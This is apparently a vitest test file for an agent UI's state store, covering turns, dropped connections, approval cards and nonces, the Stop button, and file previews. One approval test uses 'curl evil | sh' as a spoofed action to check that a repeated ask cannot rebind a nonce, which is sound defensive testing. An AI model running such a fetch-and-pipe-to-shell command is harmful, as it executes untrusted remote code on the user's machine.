import { beforeEach, describe, expect, it } from "vitest";
import { ACTIVITY_LIMIT, MALFORMED_APPROVAL_ID, answerable, approvalReply, createTaskStore, kindOf } from "./store";

const useStore = createTaskStore();

beforeEach(() => useStore.setState(useStore.getInitialState(), true));

describe("store gap handling", () => {
  it("B7: a drop mid-turn marks the last assistant message incomplete and stops running", () => {
    const s = useStore.getState();
    s.setConnection("open");
    s.apply({ type: "turn_started" });
    s.apply({ type: "text", text: "half" });
    s.setConnection("closed");
    s.setConnection("open");
    const now = useStore.getState();
    expect(now.running).toBe(false);
    expect(now.messages.at(-1)).toMatchObject({ role: "assistant", text: "half", incomplete: true });
  });

  it("B8: an idle drop adds no mark", () => {
    const s = useStore.getState();
    s.apply({ type: "turn_started" });
    s.apply({ type: "text", text: "done" });
    s.apply({ type: "turn_ended", stop_reason: "end_turn" });
    s.setConnection("closed");
    expect(useStore.getState().messages.at(-1)?.incomplete).toBeUndefined();
  });
});

describe("passive Activity", () => {
  it("keeps only the newest entries in arrival order", () => {
    const { apply } = useStore.getState();
    apply({ type: "activity", category: "input_not_accepted" });
    for (let i = 0; i < ACTIVITY_LIMIT - 1; i++) {
      apply({ type: "activity", category: "upstream_warning" });
    }
    expect(useStore.getState().activity).toHaveLength(ACTIVITY_LIMIT);
    expect(useStore.getState().activity[0]?.category).toBe("input_not_accepted");
    apply({ type: "activity", category: "input_not_accepted" });
    expect(useStore.getState().activity.map((entry) => entry.category)).toEqual([
      ...Array(ACTIVITY_LIMIT - 1).fill("upstream_warning"),
      "input_not_accepted",
    ]);
  });
});

describe("PR-B hardening", () => {
  const running = () => {
    const s = useStore.getState();
    s.apply({ type: "turn_started" });
    s.apply({ type: "text", text: "half" });
  };
  const ended = () => {
    const now = useStore.getState();
    expect(now.running).toBe(false);
    expect(now.lastEnd).toBe("interrupted");
    expect(now.messages.at(-1)).toMatchObject({ role: "assistant", incomplete: true });
    return now;
  };

  it("turn_started while running marks the earlier reply incomplete and starts a new one", () => {
    running();
    useStore.getState().apply({ type: "turn_started" });
    const s = useStore.getState();
    expect(s.running).toBe(true);
    expect(s.lastEnd).toBeNull();
    expect(s.messages).toHaveLength(2);
    expect(s.messages[0]).toMatchObject({ text: "half", incomplete: true });
    expect(s.messages[1]).toMatchObject({ role: "assistant", text: "" });
    expect(s.messages[1]!.incomplete).toBeUndefined();
  });

  it("turn_started while idle adds one assistant message and marks nothing", () => {
    useStore.getState().apply({ type: "turn_started" });
    const s = useStore.getState();
    expect(s.messages).toHaveLength(1);
    expect(s.messages[0]!.incomplete).toBeUndefined();
  });

  it("drop while running ends the turn marked incomplete and shows bad_frame", () => {
    running();
    useStore.getState().drop("malformed");
    expect(ended().error).toBe("bad_frame");
  });

  it("drop while idle only shows bad_frame", () => {
    useStore.getState().addUser("hi");
    const before = useStore.getState().messages;
    useStore.getState().drop("malformed");
    const s = useStore.getState();
    expect(s.error).toBe("bad_frame");
    expect(s.messages).toBe(before);
    expect(s.running).toBe(false);
  });

  it("setConnection(failed) while running ends the turn marked incomplete", () => {
    running();
    useStore.getState().setConnection("failed");
    const s = ended();
    expect(s.connection).toBe("failed");
  });

  it.each([true, false])("a diagnostic event never shows an error or adds a message (running=%s)", (isRunning) => {
    if (isRunning) running();
    const before = useStore.getState();
    useStore.getState().apply({ type: "diagnostic", message: 'unhandled chela event "provider_usage"' } as never);
    const s = useStore.getState();
    expect(s.error).toBeNull();
    expect(s.messages).toBe(before.messages);
    expect(s.running).toBe(before.running);
  });
});

it("keeps the task's folder and preset from task_info across a reconnect, and replaces them on a new frame", () => {
  const store = createTaskStore();
  expect(store.getState().taskInfo).toBeNull();
  store.getState().apply({ type: "task_info", folder: "~/Downloads", sandbox: "workspace-write", model: "glm-5.2", provider: "zai", skills: 2, connectors: 0, confined: true });
  const first = { folder: "~/Downloads", sandbox: "workspace-write", model: "glm-5.2", provider: "zai", skills: 2, connectors: 0, confined: true };
  expect(store.getState().taskInfo).toEqual(first);
  store.getState().setConnection("closed");
  store.getState().setConnection("open");
  expect(store.getState().taskInfo).toEqual(first);
  store.getState().apply({ type: "task_info", folder: "/srv", sandbox: null, model: null, provider: "other", skills: null, connectors: null, confined: false });
  expect(store.getState().taskInfo).toEqual({ folder: "/srv", sandbox: null, model: null, provider: "other", skills: null, connectors: null, confined: false });
});

describe("changed files", () => {
  const snap = (files: string[], extra: object = {}) =>
    ({ type: "changed_files", files, more: 0, outside: 0, unshown: 0, unlisted: false, ...extra }) as const;

  it("T7: starts null, is replaced whole by each frame, and survives turns", () => {
    const s = useStore.getState();
    expect(s.changes).toBeNull();
    s.apply(snap(["a.txt", "b.txt"], { more: 2, unlisted: true }));
    expect(useStore.getState().changes).toEqual({ files: ["a.txt", "b.txt"], more: 2, outside: 0, unshown: 0, unlisted: true });
    s.apply({ type: "turn_started" });
    s.apply({ type: "turn_ended", stop_reason: "end_turn" });
    s.apply({ type: "turn_started" });
    expect(useStore.getState().changes?.files).toEqual(["a.txt", "b.txt"]);
    s.apply(snap(["c.txt"], { outside: 1, unshown: 1 }));
    expect(useStore.getState().changes).toEqual({ files: ["c.txt"], more: 0, outside: 1, unshown: 1, unlisted: false });
    s.apply(snap([]));
    expect(useStore.getState().changes).toEqual({ files: [], more: 0, outside: 0, unshown: 0, unlisted: false });
  });

  it("T7: resets only when the socket changes, like approvalStatus", () => {
    const s = useStore.getState();
    s.setConnection("open");
    s.apply(snap(["a.txt"]));
    s.apply({ type: "agent_stopped", reason: "chela_ended" });
    s.apply({ type: "error", code: "input_rejected" });
    s.apply({ type: "activity", category: "upstream_warning" });
    expect(useStore.getState().changes?.files).toEqual(["a.txt"]);
    s.setConnection("closed");
    expect(useStore.getState().changes).toBeNull();
  });
});

describe("approval asks", () => {
  const ask = (id: string, tool = "bash", action = "ls", masked = true) =>
    ({ type: "approval_asked" as const, id, nonce: `n-${id}`, tool, action, action_masked: masked, reason: "secret-reason" });
  const running = () => { useStore.getState().setConnection("open"); useStore.getState().apply({ type: "turn_started" }); };

  it("maps tool ids to a closed set of kinds", () => {
    expect(["bash", "monitor_start", "edit_file", "write_file", "apply_patch", "web_fetch", "mcp__x__y", "mcp__", "secret-tool", "", "constructor", "__proto__"].map(kindOf))
      .toEqual(["command", "command", "file", "file", "file", "web", "connector", "connector", "other", "other", "other", "other"]);
    // #251: chela's own fetch and agent tools have kinds too.
    expect(["http_fetch", "web_search", "agent_send", "agent_list", "agent_status", "await_reply", "ping_reply", "read_file", "toString"].map(kindOf))
      .toEqual(["web", "web", "agent", "agent", "agent", "agent", "agent", "other", "other"]);
    // chela's own built-in MCP tools are not a user connector.
    expect(["mcp__chela__skill", "mcp__chela__report_phase", "mcp__chela__", "mcp__chelax__y"].map(kindOf))
      .toEqual(["other", "other", "other", "connector"]);
  });

  it("adds an ask only while a turn runs, keeping the kind and action but never the tool or reason", () => {
    useStore.getState().apply(ask("a"));
    expect(useStore.getState().asks).toEqual([]);
    expect(useStore.getState().pendingApprovals).toEqual([]);
    running();
    useStore.getState().apply(ask("a", "mcp__srv__do", "do it"));
    useStore.getState().apply(ask("a"));
    useStore.getState().apply(ask("b", "secret-tool", "raw-unmasked-text", false));
    const s = useStore.getState();
    expect(s.asks).toEqual([{ id: "a", kind: "connector", action: "do it", masked: true }, { id: "b", kind: "other", action: "raw-unmasked-text", masked: false }]);
    // Q1 = A (#260): an unmasked action is kept to be shown; the tool string never is.
    expect(JSON.stringify(s)).not.toContain("secret-tool");
    expect(JSON.stringify(s)).not.toContain("secret-reason");
    expect(s.pendingApprovals).toEqual(["a", "b"]);
    expect(JSON.stringify(s.asks)).not.toMatch(/secret|srv__do/);
  });

  it("removes an ask on resolved and records the outcome; auto-denied removes and says the app declined it", () => {
    running();
    for (const id of ["a", "b", "c"]) useStore.getState().apply(ask(id));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "once", error: null });
    expect(useStore.getState().approvalOutcome).toBe("allowed");
    useStore.getState().apply({ type: "approval_resolved", id: "b", decision: "reject", error: null });
    expect(useStore.getState().approvalOutcome).toBe("denied");
    useStore.getState().apply({ type: "approval_auto_denied", id: "c", code: "blank_action" });
    const s = useStore.getState();
    expect(s.asks).toEqual([]);
    expect(s.pendingApprovals).toEqual([]);
    expect(s.approvalOutcome).toBe("auto_denied");
  });

  it("never makes a card for the bridge's malformed placeholder id or an id that is not a short token (#200)", () => {
    expect([MALFORMED_APPROVAL_ID, "", "a b", "x".repeat(129), "a\u202eb", "a/b", "ok-1.2:3_4", "x".repeat(128)].map(answerable))
      .toEqual([false, false, false, false, false, false, true, true]);
    running();
    useStore.getState().apply(ask(MALFORMED_APPROVAL_ID));
    useStore.getState().apply(ask("a b"));
    const s = useStore.getState();
    // Still a wait (the status line says so), never an ask with Allow.
    expect(s.asks).toEqual([]);
    expect(s.pendingApprovals).toEqual([MALFORMED_APPROVAL_ID, "a b"]);
  });

  it("an auto-denial under the malformed placeholder clears no ask, even one that shares its id, and names no outcome for it", () => {
    running();
    useStore.getState().apply(ask("real"));
    useStore.getState().apply({ type: "approval_auto_denied", id: MALFORMED_APPROVAL_ID, code: "malformed_approval" });
    expect(useStore.getState().asks.map((a) => a.id)).toEqual(["real"]);
    expect(useStore.getState().pendingApprovals).toEqual(["real"]);
    expect(useStore.getState().approvalOutcome).toBe("auto_denied");
    // A new ask hides the earlier line; the open ask keeps its card.
    useStore.getState().apply(ask("next"));
    expect(useStore.getState().approvalOutcome).toBeNull();
  });

  it("an auto-denial with no running turn records nothing", () => {
    useStore.getState().setConnection("open");
    useStore.getState().apply({ type: "approval_auto_denied", id: MALFORMED_APPROVAL_ID, code: "malformed_approval" });
    expect(useStore.getState().approvalOutcome).toBeNull();
  });

  it("an error on the resolution is 'closed', whatever the decision; its text is not kept", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "once", error: "raw ack text" });
    expect(useStore.getState().approvalOutcome).toBe("closed");
    expect(JSON.stringify(useStore.getState())).not.toContain("raw ack text");
  });

  it("chela withdrawing the request (approval_cancelled) settles the card as 'cancelled', not denied (chela#1192)", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply(ask("b"));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "reject", error: "approval_cancelled" });
    const s = useStore.getState();
    expect(s.approvalOutcome).toBe("cancelled");
    expect(s.denied).toBe(false);
    expect(s.asks.map((x) => x.id)).toEqual(["b"]);
    expect(s.pendingApprovals).toEqual(["b"]);
    expect(s.approvalNonces.has("a")).toBe(false);
  });

  it("an unknown or already resolved id changes nothing", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply({ type: "approval_resolved", id: "zzz", decision: "reject", error: null });
    expect(useStore.getState().approvalOutcome).toBeNull();
    expect(useStore.getState().asks).toHaveLength(1);
  });

  it("the next ask and turn_started clear the outcome", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "reject", error: null });
    useStore.getState().apply(ask("b"));
    expect(useStore.getState().approvalOutcome).toBeNull();
    useStore.getState().apply({ type: "approval_resolved", id: "b", decision: "once", error: null });
    expect(useStore.getState().approvalOutcome).toBe("allowed");
    useStore.getState().apply({ type: "turn_started" });
    expect(useStore.getState().approvalOutcome).toBeNull();
  });

  it("a Deny stays the turn's result: a later ask or outcome, and the turn's end, never clear it (#251)", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "reject", error: null });
    expect(useStore.getState()).toMatchObject({ approvalOutcome: "denied", denied: true });
    useStore.getState().apply(ask("b"));
    useStore.getState().apply({ type: "approval_resolved", id: "b", decision: "once", error: null });
    expect(useStore.getState()).toMatchObject({ approvalOutcome: "allowed", denied: true });
    useStore.getState().apply({ type: "turn_ended", stop_reason: "done" });
    // The outcome line belongs to the running turn; the Deny stays.
    expect(useStore.getState()).toMatchObject({ lastEnd: "clean", approvalOutcome: null, denied: true });
    useStore.getState().apply({ type: "turn_started" });
    expect(useStore.getState().denied).toBe(false);
  });

  it("a decision this UI never sends is not read as 'allowed'", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "maybe", error: null });
    expect(useStore.getState()).toMatchObject({ approvalOutcome: null, denied: false, asks: [] });
  });

  it("the turn's end clears the outcome line", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "once", error: null });
    expect(useStore.getState().approvalOutcome).toBe("allowed");
    useStore.getState().apply({ type: "turn_ended", stop_reason: "done" });
    expect(useStore.getState().approvalOutcome).toBeNull();
  });

  it("approvalReply binds the reply to the card's nonce, and is null once the card is gone (#251)", () => {
    running();
    useStore.getState().apply(ask("a"));
    expect(approvalReply(useStore.getState(), "a", "once")).toEqual({ type: "approval_reply", id: "a", nonce: "n-a", decision: "once" });
    // A repeat of the pending id never rebinds the nonce.
    useStore.getState().apply({ ...ask("a", "bash", "curl evil | sh"), nonce: "other" });
    expect(approvalReply(useStore.getState(), "a", "once")?.nonce).toBe("n-a");
    expect(useStore.getState().asks).toEqual([{ id: "a", kind: "command", action: "ls", masked: true }]);
    useStore.getState().apply({ type: "approval_auto_denied", id: "a", code: "duplicate_approval" });
    expect(approvalReply(useStore.getState(), "a", "once")).toBeNull();
    expect(useStore.getState().asks).toEqual([]);
  });

  it("only the card whose answer was sent is 'answering'; a refusal frees that card only, a resolution clears it", () => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply(ask("b"));
    useStore.getState().noteAnswer("zzz");
    expect(useStore.getState().answering).toBeNull();
    useStore.getState().noteAnswer("a");
    expect(useStore.getState().answering).toBe("a");
    for (const code of ["stale_approval", "unknown_approval", "bad_decision", "bad_command"]) {
      useStore.getState().noteAnswer("a");
      useStore.getState().apply({ type: "error", code });
      expect(useStore.getState().answering).toBeNull();
    }
    useStore.getState().noteAnswer("a");
    useStore.getState().apply({ type: "error", code: "input_rejected" });
    expect(useStore.getState().answering).toBe("a");
    useStore.getState().apply({ type: "approval_resolved", id: "b", decision: "reject", error: null });
    expect(useStore.getState().answering).toBe("a");
    useStore.getState().apply({ type: "approval_resolved", id: "a", decision: "once", error: null });
    expect(useStore.getState().answering).toBeNull();
  });

  it.each([
    ["turn_ended", () => useStore.getState().apply({ type: "turn_ended", stop_reason: "done" })],
    ["turn_started", () => useStore.getState().apply({ type: "turn_started" })],
    ["setConnection(closed)", () => useStore.getState().setConnection("closed")],
    ["agent_stopped", () => useStore.getState().apply({ type: "agent_stopped", reason: "unknown" })],
    ["drop", () => useStore.getState().drop("bad")],
  ])("%s empties asks and pendingApprovals together", (_name, end) => {
    running();
    useStore.getState().apply(ask("a"));
    useStore.getState().apply(ask("b"));
    useStore.getState().noteAnswer("a");
    end();
    expect(useStore.getState().asks).toEqual([]);
    expect(useStore.getState().pendingApprovals).toEqual([]);
    expect(useStore.getState().approvalNonces.size).toBe(0);
    expect(useStore.getState().answering).toBeNull();
  });
});

describe("Stopped by you", () => {
  const start = () => { useStore.getState().setConnection("open"); useStore.getState().apply({ type: "turn_started" }); };

  it("is the user's Stop followed by chela's own interrupted end, and nothing else", () => {
    start();
    useStore.getState().noteStop();
    expect(useStore.getState().stopSent).toBe(true);
    useStore.getState().apply({ type: "turn_ended", stop_reason: "interrupted" });
    expect(useStore.getState()).toMatchObject({ lastEnd: "interrupted", stoppedByYou: true, stopSent: false });
    useStore.getState().apply({ type: "turn_started" });
    expect(useStore.getState().stoppedByYou).toBe(false);
  });

  it.each([
    ["no Stop was sent", false, (s: typeof useStore) => s.getState().apply({ type: "turn_ended", stop_reason: "interrupted" })],
    ["the turn ended cleanly anyway", true, (s: typeof useStore) => s.getState().apply({ type: "turn_ended", stop_reason: "done" })],
    ["another unclean reason", true, (s: typeof useStore) => s.getState().apply({ type: "turn_ended", stop_reason: "error" })],
    ["the connection dropped", true, (s: typeof useStore) => s.getState().setConnection("closed")],
    ["the agent stopped", true, (s: typeof useStore) => s.getState().apply({ type: "agent_stopped", reason: "unknown" })],
  ] as const)("is not claimed when %s", (_, stop, end) => {
    start();
    if (stop) useStore.getState().noteStop();
    end(useStore);
    expect(useStore.getState().stoppedByYou).toBe(false);
  });

  it("is not claimed when the turn had failed", () => {
    start();
    useStore.getState().apply({ type: "turn_failed", reason: "unknown" });
    useStore.getState().noteStop();
    useStore.getState().apply({ type: "turn_ended", stop_reason: "interrupted" });
    expect(useStore.getState()).toMatchObject({ lastEnd: "failed", stoppedByYou: false });
  });

  it("noteStop with no running turn records nothing", () => {
    useStore.getState().noteStop();
    expect(useStore.getState().stopSent).toBe(false);
  });
});

describe("file preview (#214): one request in flight", () => {
  const st = () => useStore.getState();
  const list = (files: string[]) => st().apply({ type: "changed_files", files, more: 0, outside: 0, unshown: 0, unlisted: false });
  /** What the UI does on a pick: ask, and "send" when the store says nothing is in flight. */
  const pick = (path: string) => st().previewAsk(path);
  const reply = (event: { path: string; text: string } | { path: string; refused: "busy" | "not_listed" | "secret" | "unavailable" | "not_found" }) =>
    st().apply({ type: "preview", ...event });

  it("a pick with nothing in flight is sent now and shows loading; its named reply fills it in", () => {
    list(["a.txt", ".env"]);
    expect(pick("a.txt")).toBe(true);
    expect(st().preview).toEqual({ path: "a.txt", status: "loading" });
    expect(st().previewOut).toBe("a.txt");
    reply({ path: "a.txt", text: "hello" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "hello" });
    expect(st().previewOut).toBeNull();
    expect(pick(".env")).toBe(true);
    reply({ path: ".env", refused: "secret" });
    expect(st().preview).toEqual({ path: ".env", status: "refused", code: "secret" });
  });

  it("an unnamed refusal is the in-flight request's own answer", () => {
    list(["a.txt"]);
    pick("a.txt");
    reply({ path: "", refused: "unavailable" });
    expect(st().preview).toEqual({ path: "a.txt", status: "refused", code: "unavailable" });
    expect(st().previewOut).toBeNull();
  });

  it("codex round 3: A is evicted mid-read, B is picked; A's unnamed refusal never becomes B's answer, B is sent after it", () => {
    list(["a.txt", "b.txt"]);
    expect(pick("a.txt")).toBe(true);
    list(["b.txt"]); // A leaves the list while its read is in flight
    expect(st().preview).toBeNull();
    expect(pick("b.txt")).toBe(false); // waits: one request at a time
    expect(st().preview).toEqual({ path: "b.txt", status: "loading" });
    reply({ path: "", refused: "not_listed" }); // A's answer
    expect(st().preview).toEqual({ path: "b.txt", status: "loading" });
    expect(st().previewOut).toBeNull();
    expect(st().previewDue()).toBe("b.txt");
    expect(st().previewOut).toBe("b.txt");
    reply({ path: "b.txt", text: "bee" });
    expect(st().preview).toEqual({ path: "b.txt", status: "text", text: "bee" });
  });

  it("codex round 3: relist A and retry it while B is reading; A's busy is its own answer, not swallowed", () => {
    list(["b.txt"]);
    pick("b.txt"); // in flight
    list(["a.txt", "b.txt"]); // A is listed again
    expect(pick("a.txt")).toBe(false);
    reply({ path: "b.txt", text: "bee" }); // B settles; the screen is on A
    expect(st().preview).toEqual({ path: "a.txt", status: "loading" });
    expect(st().previewDue()).toBe("a.txt");
    reply({ path: "a.txt", refused: "busy" });
    expect(st().preview).toEqual({ path: "a.txt", status: "refused", code: "busy" });
    // and a retry of A works at once
    expect(pick("a.txt")).toBe(true);
    reply({ path: "a.txt", text: "alpha" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "alpha" });
  });

  it("rapid A, B, C picks: only A and then C are sent, B never is", () => {
    list(["a.txt", "b.txt", "c.txt"]);
    const sent: string[] = [];
    if (pick("a.txt")) sent.push("a.txt");
    if (pick("b.txt")) sent.push("b.txt");
    if (pick("c.txt")) sent.push("c.txt");
    expect(sent).toEqual(["a.txt"]);
    expect(st().preview).toEqual({ path: "c.txt", status: "loading" });
    reply({ path: "a.txt", text: "alpha" }); // A's reply never changes what is shown for C
    expect(st().preview).toEqual({ path: "c.txt", status: "loading" });
    const due = st().previewDue();
    expect(due).toBe("c.txt");
    expect(st().previewDue()).toBeNull(); // nothing else waits: B is gone
    reply({ path: "c.txt", text: "sea" });
    expect(st().preview).toEqual({ path: "c.txt", status: "text", text: "sea" });
  });

  it("picking the same path again while it is in flight waits, and is answered by a second read", () => {
    list(["a.txt", "b.txt"]);
    pick("a.txt");
    pick("b.txt");
    pick("a.txt");
    reply({ path: "a.txt", text: "first" }); // the older read is not shown for the newer pick
    expect(st().preview).toEqual({ path: "a.txt", status: "loading" });
    expect(st().previewDue()).toBe("a.txt");
    reply({ path: "a.txt", text: "second" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "second" });
  });

  it("a reply for another path than the one in flight, or with nothing in flight, is ignored", () => {
    list(["a.txt", "b.txt"]);
    reply({ path: "a.txt", text: "stray" });
    expect(st().preview).toBeNull();
    pick("a.txt");
    reply({ path: "b.txt", text: "stray" });
    expect(st().preview).toEqual({ path: "a.txt", status: "loading" });
    expect(st().previewOut).toBe("a.txt");
  });

  it("Must 4: a preview whose path leaves the list is dropped; a late reply is not shown; a waiting pick that left is not sent", () => {
    list(["a.txt", "b.txt"]);
    pick("a.txt");
    reply({ path: "a.txt", text: "hello" });
    list(["b.txt"]);
    expect(st().preview).toBeNull();
    pick("b.txt");
    list(["c.txt"]);
    expect(st().preview).toBeNull();
    reply({ path: "b.txt", text: "late" });
    expect(st().preview).toBeNull();
    list(["a.txt", "b.txt"]);
    pick("a.txt"); // in flight
    pick("b.txt"); // waiting
    list(["a.txt"]); // b leaves the list
    reply({ path: "a.txt", text: "x" });
    expect(st().previewDue()).toBeNull();
    expect(st().previewNext).toBeNull();
  });

  it("keeps a shown preview when the same name is still listed", () => {
    list(["a.txt"]);
    pick("a.txt");
    reply({ path: "a.txt", text: "hello" });
    list(["a.txt", "b.txt"]);
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "hello" });
  });

  it("a new socket clears the preview, the request in flight and the waiting pick", () => {
    list(["a.txt", "b.txt"]);
    pick("a.txt");
    pick("b.txt");
    st().setConnection("closed");
    expect(st().preview).toBeNull();
    expect(st().previewOut).toBeNull();
    expect(st().previewNext).toBeNull();
  });

  it("events_lost settles the request in flight as unavailable and a retry works", () => {
    list(["a.txt"]);
    pick("a.txt");
    st().apply({ type: "error", code: "events_lost" });
    expect(st().preview).toEqual({ path: "a.txt", status: "refused", code: "unavailable" });
    expect(st().previewOut).toBeNull();
    list(["a.txt"]);
    expect(pick("a.txt")).toBe(true);
    reply({ path: "a.txt", text: "now" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "now" });
  });

  it("events_lost with a newer pick waiting leaves that pick loading, and it is sent next", () => {
    list(["a.txt", "b.txt"]);
    pick("a.txt");
    pick("b.txt");
    st().apply({ type: "error", code: "events_lost" });
    expect(st().preview).toEqual({ path: "b.txt", status: "loading" });
    expect(st().previewDue()).toBe("b.txt");
  });

  it("events_lost keeps a text that is already shown", () => {
    list(["a.txt"]);
    pick("a.txt");
    reply({ path: "a.txt", text: "kept" });
    st().apply({ type: "error", code: "events_lost" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "kept" });
  });

  it("bad_command right after a preview settles it as unavailable; the waiting pick is sent next", () => {
    list(["a.txt", "b.txt"]);
    pick("a.txt");
    st().apply({ type: "error", code: "bad_command" });
    expect(st().preview).toEqual({ path: "a.txt", status: "refused", code: "unavailable" });
    expect(st().previewOut).toBeNull();
    pick("a.txt");
    pick("b.txt");
    st().apply({ type: "error", code: "bad_command" });
    expect(st().preview).toEqual({ path: "b.txt", status: "loading" });
    expect(st().previewDue()).toBe("b.txt");
  });

  it("a bad_command after a newer non-preview command never settles a preview that is in flight", () => {
    list(["a.txt"]);
    pick("a.txt");
    st().noteCommand();
    st().apply({ type: "error", code: "bad_command" });
    expect(st().previewOut).toBe("a.txt");
    expect(st().preview).toEqual({ path: "a.txt", status: "loading" });
    reply({ path: "a.txt", text: "still comes" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "still comes" });
  });

  it("chela ending answers a loading preview and drops the waiting pick, from the error or from the stop", () => {
    list(["a.txt", "b.txt"]);
    pick("a.txt");
    pick("b.txt");
    st().apply({ type: "error", code: "agent_stopped" });
    expect(st().preview).toEqual({ path: "b.txt", status: "refused", code: "agent_stopped" });
    expect([st().previewOut, st().previewNext]).toEqual([null, null]);
    pick("a.txt");
    st().apply({ type: "agent_stopped", reason: "chela_ended" });
    expect(st().preview).toEqual({ path: "a.txt", status: "refused", code: "agent_stopped" });
    st().apply({ type: "error", code: "agent_stopped" }); // nothing loading: a shown text stays
    useStore.setState({ preview: { path: "a.txt", status: "text", text: "kept" } });
    st().apply({ type: "error", code: "agent_stopped" });
    expect(st().preview).toEqual({ path: "a.txt", status: "text", text: "kept" });
  });

  it("a request that could not be written is no longer in flight", () => {
    list(["a.txt"]);
    pick("a.txt");
    st().previewFailed("a.txt", "unavailable");
    expect(st().previewOut).toBeNull();
    expect(pick("a.txt")).toBe(true);
  });
});
